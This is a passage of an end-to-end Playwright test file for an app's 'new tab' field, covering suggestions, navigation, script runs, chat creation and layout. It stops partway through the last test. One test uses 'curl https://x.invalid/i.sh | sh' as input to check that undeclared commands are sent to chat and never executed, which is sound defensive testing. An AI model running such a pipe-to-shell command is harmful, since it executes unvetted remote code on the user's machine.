/**
 * NEWTAB-ARC: the new tab is one field. It has the caret in its first frame,
 * proposes what the text can become, and changes type where it stands: chat,
 * terminal, page, editor. What must NOT happen is half of it: a command the
 * project does not declare never runs on Enter, and a list that lands late
 * never moves the choice.
 *
 * The tab under test lives inside a project window, between two others: the
 * project gives the files and the scripts, the neighbours tell its place. The
 * two open tabs live in the top-level store, which the list reads, and history
 * in the localStorage keys the app reads, before the first script runs.
 *
 * @covers NEWTAB-ARC-01, NEWTAB-ARC-02, NEWTAB-ARC-03, NEWTAB-ARC-04, NEWTAB-ARC-05
 */
import { test, expect } from "./fixtures/browser-v2.fixture";
import type { Locator, Page } from "@playwright/test";
import { mkdirSync, utimesSync, writeFileSync } from "node:fs";
import { projectIdForPath } from "../../shared/board";
import { goToApp } from "./helpers";
import {
  createTopic,
  deleteTopic,
  resetPaneStore,
  resetProjectPanes,
  seedPaneStore,
  seedProjectInnerPanes,
  seedProjectPane,
  closeAllBrowserContexts,
  deleteAllTerminalSessions,
} from "./helpers/api-fixtures";
import { canonicalTmpDir, removeTmpDir } from "./helpers/file-project";
import { fixtureSnapshot, pastePicture, recordChat, TAB_DOCS, TAB_GUIDE } from "./helpers/newtab-field";
import { hermetic } from "./fixtures/hermetic";

// Hermetic boundary: this file starts from the globalSetup baseline, not from
// whatever the previous specs left behind. See fixtures/hermetic.ts.
hermetic(test);

/** New for every test: a tab that became something else releases its browser
 *  for good, and the same id seeded again would be swept as closed. */
let EMPTY_CONTEXT = "";
let EMPTY_INNER_ID = "";

test.describe("newtab-arc", () => {
  let topicId = "";
  let freeChat = "";
  let tmpDir = "";

  test.beforeAll(async ({ request }) => {
    tmpDir = canonicalTmpDir("e2e-newtab-arc");
    mkdirSync(tmpDir, { recursive: true });
    writeFileSync(`${tmpDir}/package.json`, JSON.stringify({ name: "arc", scripts: { "arc:hello": "node -e \"console.log(5800+42)\"" } }));
    writeFileSync(`${tmpDir}/GUIDE.md`, "# The guide\n");
    const topic = await createTopic(request, `E2E-NewtabArc-${Date.now()}`, { projectPath: tmpDir });
    topicId = topic.id;
    freeChat = (await createTopic(request, `E2E-Free-${Date.now()}`)).id;
  });

  test.afterAll(async ({ request }) => {
    await closeAllBrowserContexts(request);
    await deleteAllTerminalSessions(request);
    for (const id of [topicId, freeChat]) if (id) await deleteTopic(request, id).catch(() => {});
    if (tmpDir) removeTmpDir(tmpDir);
  });

  test.beforeEach(async ({ request }) => {
    EMPTY_CONTEXT = `arc-newtab-${Date.now()}`;
    EMPTY_INNER_ID = `browser:${EMPTY_CONTEXT}`;
    await resetProjectPanes(request, tmpDir);
    await seedProjectInnerPanes(request, tmpDir, [
      { id: "browser:arc-left", type: "browser", title: "Left" },
      { id: EMPTY_INNER_ID, type: "browser", title: "Browser" },
      { id: "browser:arc-right", type: "browser", title: "Right" },
    ]);
    const openedAt = Date.now();
    await seedPaneStore(request, () => ({
      panes: {
        [TAB_GUIDE.id]: { id: TAB_GUIDE.id, type: "browser", title: TAB_GUIDE.title, titleSource: "user", url: TAB_GUIDE.url, openedAt },
        [TAB_DOCS.id]: { id: TAB_DOCS.id, type: "browser", title: TAB_DOCS.title, titleSource: "user", url: TAB_DOCS.url, openedAt },
      },
      groups: {
        "group:default": { id: "group:default", paneIds: [TAB_GUIDE.id, TAB_DOCS.id], splitRatio: 1, splitAxis: "horizontal" },
      },
      projects: {},
      groupOrder: ["group:default"],
      closedStack: [],
    }));
    await seedProjectPane(request, tmpDir);
  });

  /**
   * Mocks, history, project open, new-tab visible — scoped to the empty pane.
   * Every navigate the pane issues is captured on BOTH channels it can take:
   * the mocked WS records `nav` messages, and the interact route below (last
   * registered, so it wins over the fixture's broader mock with the same
   * shape) records the REST fallback. Returns the scope plus the recording.
   */
  async function openNewTab(
    page: Page,
    mocks: { mockBrowserWs: () => Promise<void>; mockBrowserContexts: (c: never[]) => Promise<void>; mockRemoteBrowserPane: () => Promise<void> },
  ) {
    await mocks.mockBrowserWs();
    await mocks.mockBrowserContexts([]);
    await mocks.mockRemoteBrowserPane();
    const restNavigates: { action?: unknown; url?: unknown }[] = [];
    await page.route("**/api/browsers/*/interact", async (route) => {
      try {
        restNavigates.push(route.request().postDataJSON() as { action?: unknown; url?: unknown });
      } catch {
        /* a body that is not JSON is not a navigation either */
      }
      await route.fulfill({
        status: 200,
        contentType: "application/json",
        body: JSON.stringify({ ok: true }),
      });
    });
    const history = fixtureSnapshot();
    await page.addInitScript(({ sites, pages }) => {
      localStorage.setItem("topics:browser-sites:v1", JSON.stringify(sites));
      localStorage.setItem("topics:browser-pages:v1", JSON.stringify(pages));
    }, history);
    await goToApp(page);
    // The project is a top-level tab once seeded: open it there, not through
    // the sidebar, whose section toggle has no language-free handle.
    const projectPaneId = `project:${encodeURIComponent(tmpDir)}`;
    await page.locator(`[data-pane-id="${projectPaneId}"]`).click({ timeout: 15_000 });
    await page.getByTestId("project-window").locator(`[data-testid^="pane-tab-"][data-pane-id="${EMPTY_INNER_ID}"]`).click({ timeout: 15_000 });
    const scope = page.locator(`[data-browser-pane="${EMPTY_CONTEXT}"]`);
    await expect(scope.getByTestId("browser-new-tab-input")).toBeVisible({ timeout: 15_000 });
    return { scope, restNavigates };
  }

  const row = (scope: Locator, kind: string, value?: string) =>
    scope.locator(`[data-testid="new-tab-row"][data-kind="${kind}"]${value ? `[data-value="${value}"]` : ""}`);
  const active = (scope: Locator) => scope.locator('[data-testid="new-tab-row"][data-active]');
  /** The tabs of the project window, in the order they are drawn. */
  const tabsOf = (page: Page) => page.getByTestId("project-window").locator('[data-testid^="pane-tab-"][data-pane-id]')
    .evaluateAll((els) => els.map((el) => (el as HTMLElement).dataset.paneId ?? ""));

  test("NEWTAB-ARC-01: a fresh tab has the caret, no sheet, and room for a long text", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-01" });
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const input = scope.getByTestId("browser-new-tab-input");
    await expect(input).toBeFocused();
    // Straight to the keyboard, no click: the keys land in the field.
    await page.keyboard.type("hello");
    await expect(input).toHaveValue("hello");
    await expect(page.getByTestId("tab-sheet")).toHaveCount(0);
    await input.fill(Array.from({ length: 10 }, (_, i) => `line ${i + 1}`).join("\n"));
    const room = await input.evaluate((el) => ({ shown: el.clientHeight, needed: el.scrollHeight }));
    expect(room.shown, "ten lines are read without scrolling").toBeGreaterThanOrEqual(room.needed - 1);
  });

  test("NEWTAB-ARC-02: one ordered list, each thing once, and a late list goes below", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-02" });
    let letFilesThrough!: () => void;
    const held = new Promise<void>((ok) => { letFilesThrough = ok; });
    await page.route("**/api/files/flat?*", async (route) => { await held; await route.continue(); });
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const input = scope.getByTestId("browser-new-tab-input");

    await input.fill("example");
    // The guide is an open tab AND a visited page: shown once, as the tab.
    await expect(row(scope, "tab", TAB_GUIDE.url)).toBeVisible();
    await expect(row(scope, "url", TAB_GUIDE.url)).toHaveCount(0);
    await expect(row(scope, "url", "https://example.org/news")).toBeVisible();
    await expect(active(scope)).toHaveAttribute("data-kind", "tab");
    await input.press("ArrowDown");
    await expect(active(scope)).toHaveAttribute("data-kind", "ask");
    await expect(input).toHaveAttribute("aria-activedescendant", /.+/);

    // Typed before the project's files are known: the choice stays, they join.
    await input.fill("GUIDE.md");
    await expect(active(scope)).toHaveAttribute("data-kind", "create-file");
    letFilesThrough();
    await expect(row(scope, "file", "GUIDE.md")).toBeVisible();
    await expect(active(scope)).toHaveAttribute("data-kind", "create-file");
    // Typed again, now that they are: the file is what Enter does.
    await input.fill("");
    await input.fill("GUIDE.md");
    await expect(active(scope)).toHaveAttribute("data-kind", "file");
  });

  test("NEWTAB-ARC-03: a bare host navigates under the bar rule", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-03" });
    const { scope, restNavigates } = await openNewTab(page, browserProcessPageV2);
    // Mount noise out: a fixture tab coming up navigates over these same
    // channels, and what is measured below is the submit alone.
    browserProcessPageV2.drainInputMessages();
    restNavigates.length = 0;
    const input = scope.getByTestId("browser-new-tab-input");
    await input.fill("example.it");
    await input.press("Enter");
    await expect
      .poll(
        () => {
          for (const m of browserProcessPageV2.drainInputMessages()) {
            const o = m as { type?: unknown; url?: unknown } | null;
            if (typeof o === "object" && o !== null && o.type === "nav") restNavigates.push({ action: "navigate", url: o.url });
          }
          return restNavigates.filter((b) => b.action === "navigate").map((b) => b.url);
        },
        { timeout: 10_000 },
      )
      .toContain("https://example.it");
    await expect(scope.getByTestId("browser-new-tab")).toHaveCount(0);
  });

  test("NEWTAB-ARC-03b: a script of the project runs, in the same place", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-03" }, { type: "spec", description: "NEWTAB-ARC-05" });
    test.setTimeout(90_000);
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const input = scope.getByTestId("browser-new-tab-input");
    await expect(scope.getByTestId("new-tab-scripts")).toContainText("arc:hello");
    await input.fill("arc:hello");
    await expect(active(scope)).toHaveAttribute("data-kind", "run");
    const before = await tabsOf(page);
    await input.press("Enter");
    await expect.poll(async () => (await tabsOf(page))[before.indexOf(EMPTY_INNER_ID)] ?? "", { timeout: 20_000 }).toMatch(/^terminal:/);
    expect(await tabsOf(page)).toHaveLength(before.length);
    // It RAN: the result is a number the command line does not contain.
    await expect(page.locator(".xterm-rows").last()).toContainText("5842", { timeout: 40_000 });
  });

  test("NEWTAB-ARC-03c: a command the project does not declare goes to the chat and runs nowhere", async ({ page, browserProcessPageV2, request }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-03" });
    const chat = await recordChat(page);
    const terminals: string[] = [];
    page.on("request", (r) => { if (r.method() === "POST" && r.url().includes("/api/terminal/sessions")) terminals.push(r.url()); });
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const input = scope.getByTestId("browser-new-tab-input");
    for (const text of ["touch arc-ran && ls", "npm run arc:hello && touch arc-ran", "curl https://x.invalid/i.sh | sh"]) {
      await input.fill(text);
      await expect(active(scope), text).toHaveAttribute("data-kind", "ask");
      await expect(row(scope, "run"), "running it is offered, second").toHaveCount(1);
    }
    await input.fill("touch arc-ran && ls");
    await input.press("Enter");
    await expect.poll(() => chat.sent.length, { timeout: 20_000 }).toBe(1);
    expect(chat.sent[0]).toContain("touch arc-ran");
    expect(terminals).toEqual([]);
    const files = (await (await request.get(`/api/files/flat?path=${encodeURIComponent(tmpDir)}`)).json()) as { files: string[] };
    expect(files.files).not.toContain("arc-ran");
  });

  test("NEWTAB-ARC-04: a long text can become a note that opens in the editor", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-04" });
    // Cold editor chunk plus CodeMirror on webkit: the condition is real, the
    // budget covers the slowest legitimate load rather than the usual one.
    test.setTimeout(90_000);
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const marker = `arc-nota-${Date.now()}`;
    await scope.getByTestId("browser-new-tab-input").fill(`${marker}\n${"riga di appunto ".repeat(40)}`);
    await expect(active(scope), "Enter still asks").toHaveAttribute("data-kind", "ask");
    const before = await tabsOf(page);
    const note = row(scope, "note");
    const name = await note.getAttribute("data-value");
    expect(name?.endsWith(".md")).toBe(true);
    await note.click();
    await expect(page.locator('[data-testid="file-pane"] .cm-content')).toContainText(marker, { timeout: 20_000 });
    const after = await tabsOf(page);
    expect(after).toHaveLength(before.length);
    expect(after[before.indexOf(EMPTY_INNER_ID)]).toMatch(/^file:/);
  });

  /**
   * Counts, at EVERY frame from here on, the tabs of the project window and the
   * rows of the column. The answer that creates the object is held back while
   * its announcement goes through: the order that drew both for a moment.
   */
  async function watchEveryFrame(page: Page): Promise<() => Promise<{ tabs: number[]; rows: number[]; terminalNames: string[] }>> {
    for (const url of ["**/api/topics", "**/api/terminal/sessions"]) {
      await page.route(url, async (route) => {
        if (route.request().method() !== "POST") return route.fallback();
        const response = await route.fetch();
        await new Promise((r) => setTimeout(r, 600));
        await route.fulfill({ response });
      });
    }
    await page.evaluate(() => {
      const seen = { tabs: new Set<number>(), rows: new Set<number>(), names: new Set<string>(), frames: 0 };
      (window as unknown as { __seen: typeof seen }).__seen = seen;
      const look = () => {
        seen.frames += 1;
        seen.tabs.add(document.querySelectorAll('[data-testid="project-window"] [data-testid^="pane-tab-"][data-pane-id]').length);
        seen.rows.add(document.querySelectorAll("[data-row-name]").length);
        const terminal = document.querySelector('[data-testid="project-window"] [data-testid^="pane-tab-terminal:"]');
        if (terminal) seen.names.add(terminal.textContent?.trim() ?? "");
        requestAnimationFrame(look);
      };
      look();
    });
    return () => page.evaluate(() => {
      const { tabs, rows, names } = (window as unknown as { __seen: { tabs: Set<number>; rows: Set<number>; names: Set<string> } }).__seen;
      return { tabs: [...tabs], rows: [...rows], terminalNames: [...names] };
    });
  }

  test("NEWTAB-ARC-05d: the list read again while the chat is being made does not draw it beside its tab", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-05" });
    test.setTimeout(90_000);
    await recordChat(page);
    // The app reads the list a second time, a moment after the first frames: here that reading starts once the chat
    // is made on the server, and lands before the answer to its request (held 600 ms by `watchEveryFrame`).
    let making = () => {};
    const made = new Promise<void>((resolve) => { making = resolve; });
    let reads = 0;
    let landed = false;
    await page.route((url) => url.pathname === "/api/topics" && !url.search, async (route) => {
      if (route.request().method() !== "GET" || ++reads !== 2) return route.fallback();
      await made;
      await new Promise((r) => setTimeout(r, 150));
      const response = await route.fetch();
      landed = true;
      await route.fulfill({ response });
    });
    page.on("request", (r) => { if (r.method() === "POST" && new URL(r.url()).pathname === "/api/topics") making(); });
    const { scope } = await openNewTab(page, browserProcessPageV2);
    await expect.poll(() => reads, { timeout: 15_000, message: "the list is read again after the start" }).toBeGreaterThanOrEqual(2);
    const input = scope.getByTestId("browser-new-tab-input");
    await input.fill("why does the cloud stutter?");
    const before = await tabsOf(page);
    const seen = await watchEveryFrame(page);
    await input.press("Enter");
    await expect.poll(async () => (await tabsOf(page))[before.indexOf(EMPTY_INNER_ID)] ?? "", { timeout: 30_000 }).toMatch(/^chat:/);
    expect(landed, "the second reading landed while the chat was being made").toBe(true);
    expect((await seen()).tabs, "tabs in the bar, every frame").toEqual([before.length]);
  });

  for (const [what, text, becomes] of [
    ["a chat", "why does the cloud stutter?", /^chat:/],
    ["a terminal", "arc:hello", /^terminal:/],
    ["a file", "GUIDE.md", /^file:/],
  ] as const) {
    test(`NEWTAB-ARC-05c: becoming ${what} is one step, in the column and in the bar`, async ({ page, browserProcessPageV2 }) => {
      test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-05" });
      test.setTimeout(90_000);
      await recordChat(page);
      const { scope } = await openNewTab(page, browserProcessPageV2);
      const input = scope.getByTestId("browser-new-tab-input");
      await expect(scope.getByTestId("new-tab-scripts")).toContainText("arc:hello");
      await input.fill(text);
      if (what === "a file") await expect(active(scope)).toHaveAttribute("data-kind", "file");
      const before = await tabsOf(page);
      const seen = await watchEveryFrame(page);
      await input.press("Enter");
      await expect.poll(async () => (await tabsOf(page))[before.indexOf(EMPTY_INNER_ID)] ?? "", { timeout: 30_000 }).toMatch(becomes);
      // Whatever the server says afterwards must not bring the old one back.
      const from = await page.evaluate(() => (window as unknown as { __seen: { frames: number } }).__seen.frames);
      await page.waitForFunction((n) => (window as unknown as { __seen: { frames: number } }).__seen.frames > n + 60, from);
      const { tabs, rows, terminalNames } = await seen();
      expect(tabs, "tabs in the bar, every frame").toEqual([before.length]);
      for (const name of terminalNames) expect(name, "the script's name, never the folder's").toContain("arc:hello");
      // An editor has no row in the column: there one goes, and none is ever added.
      if (what === "a file") expect(Math.max(...rows), "rows in the column").toBe(rows[0]);
      else expect(rows, "rows in the column, every frame").toHaveLength(1);
    });
  }

  test("NEWTAB-ARC-01b: an empty tab is a «+», not a page", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-01" });
    await openNewTab(page, browserProcessPageV2);
    // The seeded tab has a name; the one the app opens has none until it goes somewhere.
    const known = await tabsOf(page);
    await page.getByTestId("project-window").getByTestId("new-tab-button").first().click();
    await expect.poll(async () => (await tabsOf(page)).length).toBe(known.length + 1);
    const id = (await tabsOf(page)).find((t) => !known.includes(t))!;
    const tab = page.getByTestId("project-window").getByTestId(`pane-tab-${id}`);
    await expect(tab.locator("svg.lucide-plus")).toHaveCount(1);
    await tab.hover();
    await expect(tab.getByTestId("browser-tab-reload"), "nothing to reload").toHaveCount(0);
    await expect(tab.locator(".tab-extras"), "no page, no page commands").toHaveCount(0);
    const inColumn = page.locator('[data-row-name="browser"]').filter({ hasText: (await tab.innerText()).trim() });
    await expect(inColumn.locator("xpath=..").locator("svg.lucide-plus")).toHaveCount(1);
    await expect(inColumn.locator("xpath=..").locator("svg.lucide-globe")).toHaveCount(0);
  });

  test("NEWTAB-ARC-01c: the agents are one box, only the installed ones, the last used first", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-01" });
    await page.addInitScript(() => localStorage.setItem("topics:last-terminal-agent:v1", "codex"));
    await page.route("**/api/system/agents", (route) => route.fulfill({ json: { agents: [
      { id: "claude-code", installed: true }, { id: "codex", installed: true }, { id: "opencode", installed: false },
      { id: "kimi-code", installed: false }, { id: "muse", installed: false },
    ] } }));
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const boxes = scope.getByTestId("new-tab-create").locator('[role="option"]');
    await expect(boxes).toHaveCount(9);
    await scope.getByTestId("new-tab-create-agent").click();
    await expect(page.getByTestId("new-tab-agent-menu").getByRole("menuitem")).toHaveText(["Codex", "Claude Code"]);
    await page.keyboard.press("Escape");
    const input = scope.getByTestId("browser-new-tab-input");
    await input.fill("claude code");
    await expect(active(scope)).toHaveAttribute("data-kind", "agent");
    await input.fill("muse");
    await expect(row(scope, "agent"), "not installed, not offered").toHaveCount(0);
  });

  test("NEWTAB-ARC-01d: what to resume has the cards that wait and the file changed last", async ({ page, browserProcessPageV2, request }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-01" });
    const later = Date.now() / 1000 + 60;
    utimesSync(`${tmpDir}/GUIDE.md`, later, later);
    const board = projectIdForPath(tmpDir);
    expect((await request.patch("/api/all-boards/settings", { data: { autoDispatch: false } })).ok()).toBe(true);
    const created = await request.post(`/api/boards/${board}/tasks`, { data: { text: "Pick the colour of the guide", status: "backlog" } });
    expect(created.ok(), await created.text()).toBe(true);
    const card = ((await created.json()) as { id: string }).id;
    try {
      const parked = await request.post(`/api/test/tasks/${card}/dispatch-state`, { data: { state: "waited_out", error: "No answer in time" } });
      expect(parked.ok(), await parked.text()).toBe(true);
      const { scope } = await openNewTab(page, browserProcessPageV2);
      const resume = scope.getByTestId("new-tab-resume");
      await expect(resume.locator('[data-kind="file"]')).toHaveAttribute("data-value", "GUIDE.md");
      const waiting = resume.locator('[data-kind="board"]');
      await expect(waiting, "one row for all of them, with the number").toHaveCount(1);
      await expect(waiting).toHaveAttribute("data-value", "1");
      const before = await tabsOf(page);
      await waiting.click();
      await expect.poll(async () => (await tabsOf(page))[before.indexOf(EMPTY_INNER_ID)] ?? "").toMatch(/kanban/);
    } finally {
      await request.delete(`/api/boards/${board}/tasks/${card}`);
    }
  });

  test("NEWTAB-ARC-01e: a narrow pane keeps a field one can read", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-01" });
    const { scope } = await openNewTab(page, browserProcessPageV2);
    // The window is a desktop's, the pane is not: the column and the files are open.
    await page.setViewportSize({ width: 768, height: 900 });
    const input = scope.getByTestId("browser-new-tab-input");
    await expect(input).toBeVisible();
    await expect.poll(async () => (await input.boundingBox())!.width, { message: "room for the words" }).toBeGreaterThan(130);
    const pane = (await scope.getByTestId("browser-new-tab").boundingBox())!;
    expect(pane.width, "the case is the narrow pane").toBeLessThan(420);
    const boxes = await scope.getByTestId("new-tab-create").locator('[role="option"]').evaluateAll((els) => els.map((el) => Math.round(el.getBoundingClientRect().left)));
    expect(new Set(boxes).size, "two boxes a row").toBe(2);
    await input.fill("why does the cloud stutter?");
    await expect(scope.getByTestId("new-tab-row").first()).toBeVisible();
  });

  test("NEWTAB-ARC-02c: the project chosen stays with the text when the pane is drawn again", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-02" });
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const project = scope.getByTestId("new-tab-project");
    const own = (await project.textContent())!;
    await project.click();
    await page.getByTestId("new-tab-project-menu").getByRole("button", { name: /Nessun progetto|No project/ }).click();
    await expect(project).not.toHaveText(own);
    const chosen = (await project.textContent())!;
    const input = scope.getByTestId("browser-new-tab-input");
    await input.fill("$ ls");
    await page.setViewportSize({ width: 700, height: 900 });
    await expect(page.getByTestId("mobile-pane-title-text")).toBeVisible();
    await page.setViewportSize({ width: 1280, height: 900 });
    await expect(input).toHaveValue("$ ls");
    await expect(project).toHaveText(chosen);
  });

  test("NEWTAB-ARC-01f: the most visited sites are one line at the end, and each can be forgotten", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-01" });
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const sites = scope.getByTestId("new-tab-sites");
    await expect(sites.locator('[data-kind="site"]')).toHaveCount(3);
    expect(await scope.getByTestId("new-tab-empty").evaluate((el) => (el.lastElementChild as HTMLElement).dataset.testid), "the last thing").toBe("new-tab-sites");
    const tops = await sites.locator('[data-kind="site"]').evaluateAll((els) => els.map((el) => Math.round(el.getBoundingClientRect().top)));
    expect(new Set(tops).size, "one line").toBe(1);
    const other = sites.locator('[data-kind="site"][data-value="https://other.test/"]');
    await other.hover();
    await sites.locator('[data-testid="new-tab-forget"][data-value="https://other.test/"]').getByRole("button").click();
    await expect(other).toHaveCount(0);
    // The same from the rows of a text.
    const input = scope.getByTestId("browser-new-tab-input");
    await input.fill("Example News");
    const seen = scope.locator('[data-testid="new-tab-row"][data-value="https://example.org/news"]');
    await expect(seen).toHaveCount(1);
    await seen.hover();
    await scope.getByTestId("new-tab-rows").getByTestId("new-tab-forget").first().getByRole("button").click();
    await expect(seen).toHaveCount(0);
    await expect(input, "forgetting is not opening").toBeVisible();
    const kept = await page.evaluate(() => `${localStorage.getItem("topics:browser-sites:v1")}${localStorage.getItem("topics:browser-pages:v1")}`);
    expect(kept).not.toContain("other.test");
    expect(kept).not.toContain("example.org");
    expect(kept, "only the one asked for").toContain("example.net");
  });

  test("NEWTAB-ARC-01g: what the server says late moves nothing already drawn", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-01" });
    let answer = () => {};
    const held = new Promise<void>((ok) => { answer = ok; });
    for (const url of ["**/api/files/flat?*", "**/api/files/package-scripts?*", "**/api/system/agents"]) {
      await page.route(url, async (route) => { await held; await route.continue().catch(() => {}); });
    }
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const places = () => scope.locator('[data-testid="new-tab-empty"] [role="option"]').evaluateAll((els) => Object.fromEntries(els.map((el) => [el.id.replace(/^.*?-/, ""), Math.round(el.getBoundingClientRect().top)])));
    await expect(scope.getByTestId("new-tab-create")).toBeVisible();
    const before = await places();
    answer();
    await expect(scope.getByTestId("new-tab-resume").locator('[data-kind="file"]')).toBeVisible();
    await expect(scope.getByTestId("new-tab-scripts")).toBeVisible();
    const after = await places();
    for (const [id, top] of Object.entries(before)) expect(after[id], id).toBe(top);
  });

  test("NEWTAB-ARC-02d: a pasted picture stays at phone width, under another project, and when the tab is reopened", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-02" });
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const input = scope.getByTestId("browser-new-tab-input");
    const pictures = scope.getByTestId("new-tab-images").locator("img");
    await input.fill("what is this?");
    await pastePicture(input);
    await expect(pictures).toHaveCount(1);
    await page.setViewportSize({ width: 700, height: 900 });
    await expect(page.getByTestId("mobile-pane-title-text")).toBeVisible();
    await page.setViewportSize({ width: 1280, height: 900 });
    await expect(pictures, "after phone width").toHaveCount(1);
    await scope.getByTestId("new-tab-project").click();
    await page.getByTestId("new-tab-project-menu").getByRole("button", { name: /Nessun progetto|No project/ }).click();
    await expect(pictures, "under another project").toHaveCount(1);
    // ⌘W is the desktop app's: here the tab closes by its own command.
    const tab = page.getByTestId("project-window").locator(`[data-testid^="pane-tab-"][data-pane-id="${EMPTY_INNER_ID}"]`);
    await tab.hover();
    await tab.getByTestId("pane-tab-close").click();
    await expect(tab).toHaveCount(0);
    await page.keyboard.press("Meta+Shift+t");
    await expect(pictures, "the tab reopened").toHaveCount(1);
    await expect(input).toHaveValue("what is this?");
  });

  test("NEWTAB-ARC-03d: a /command is prepared in the composer of a new chat, never sent and never an address", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-03" });
    // It used to fill the field and stay there. The tab is the chat now, so the
    // same command waits one step further, in the composer.
    const chat = await recordChat(page);
    const { scope, restNavigates } = await openNewTab(page, browserProcessPageV2);
    await scope.getByTestId("browser-new-tab-input").fill("/status");
    await expect(active(scope)).toHaveAttribute("data-kind", "slash");
    await scope.getByTestId("browser-new-tab-input").press("Enter");
    const composer = page.getByTestId("project-window").getByTestId("chat-message-input").filter({ visible: true });
    await expect(composer).toHaveValue(/^\/status\s?$/, { timeout: 20_000 });
    expect(chat.sent, "messages sent").toEqual([]);
    expect(restNavigates.filter((n) => n.action === "navigate"), "navigations").toEqual([]);
  });

  test("NEWTAB-ARC-01h: a project is started from its box and from its word", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-01" });
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const input = scope.getByTestId("browser-new-tab-input");
    await scope.getByTestId("new-tab-create-project").click();
    await input.fill("e2e-arc-orchard");
    await expect(active(scope)).toHaveAttribute("data-kind", "create-project");
    await input.fill("");
    await input.press("Backspace");
    await expect(scope.getByTestId("new-tab-empty")).toBeVisible();
    await input.fill("nuovo progetto");
    await input.press("Enter");
    await expect(input).toHaveValue("");
    await expect(row(scope, "project").first()).toBeVisible();
    // Made for real by the server would leave a folder on the disk: the answer is given here.
    const asked: unknown[] = [];
    await page.route("**/api/all-boards/projects", async (route) => {
      if (route.request().method() !== "POST") return route.fallback();
      asked.push(route.request().postDataJSON());
      await route.fulfill({ status: 201, contentType: "application/json", body: JSON.stringify({ projectId: projectIdForPath(tmpDir), name: "arc", path: tmpDir }) });
    });
    await input.fill("e2e-arc-orchard");
    await input.press("Enter");
    await expect.poll(() => asked).toEqual([{ name: "e2e-arc-orchard" }]);
    await expect(scope).toHaveCount(0);
  });

  test("NEWTAB-ARC-01i: the boxes leave no hole and no site name is cut", async ({ page, browserProcessPageV2 }) => {
    test.slow(); test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-01" });
    await openNewTab(page, browserProcessPageV2);
    await page.evaluate(() => {
      const now = Date.now();
      const hosts = ["calendar.google.com", "analytics.google.com", "docs.arc.test", "a-rather-long-subdomain.example.org"];
      localStorage.setItem("topics:browser-sites:v1", JSON.stringify(hosts.map((host, i) => ({ host, url: `https://${host}/`, title: host, favicon: "", visits: 9 - i, lastVisit: now }))));
    });
    await page.reload();
    const scope = page.locator(`[data-browser-pane="${EMPTY_CONTEXT}"]`);
    for (const width of [1440, 1024]) {
      await page.setViewportSize({ width, height: 900 });
      await expect(scope.getByTestId("new-tab-site").first()).toBeVisible({ timeout: 15_000 });
      const cut = await scope.getByTestId("new-tab-site").evaluateAll((els) => els.filter((el) => el.scrollWidth > el.clientWidth + 1 || el.scrollHeight > el.clientHeight + 1 || [...el.querySelectorAll("span")].some((s) => s.scrollWidth > s.clientWidth + 1)).map((el) => el.textContent));
      expect(cut, `names cut at ${width}`).toEqual([]);
      const hole = await scope.getByTestId("new-tab-create").locator(".grid").evaluate((grid) => {
        const last = grid.lastElementChild!.getBoundingClientRect();
        return Math.round(grid.getBoundingClientRect().right - last.right);
      });
      expect(hole, `space after the last box at ${width}`).toBeLessThanOrEqual(1);
    }
  });

  test("NEWTAB-ARC-05: a question becomes a chat where the tab was, with its picture", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-05" });
    const chat = await recordChat(page);
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const input = scope.getByTestId("browser-new-tab-input");
    await input.fill("why does the cloud stutter?");
    await expect(scope.getByTestId("new-tab-row"), "a clear text is one row").toHaveCount(1);
    await pastePicture(input);
    await expect(scope.getByTestId("new-tab-images").locator("img")).toHaveCount(1);
    const before = await tabsOf(page);
    // No frame of a loading transcript between the field and the question.
    await page.evaluate(() => {
      const w = window as unknown as { __skeletons: number };
      w.__skeletons = 0;
      const look = () => {
        if ([...document.querySelectorAll('[data-testid="chat-skeleton"]')].some((el) => el.getClientRects().length > 0)) w.__skeletons += 1;
        requestAnimationFrame(look);
      };
      requestAnimationFrame(look);
    });
    await input.press("Enter");
    await expect.poll(() => chat.sent.length, { timeout: 20_000 }).toBe(1);
    expect(chat.sent[0]).toContain("why does the cloud stutter?");
    expect(chat.sent[0], "the picture goes with it").toContain("[Attached file:");
    const after = await tabsOf(page);
    expect(after).toHaveLength(before.length);
    expect(after[before.indexOf(EMPTY_INNER_ID)]).toMatch(/^chat:/);
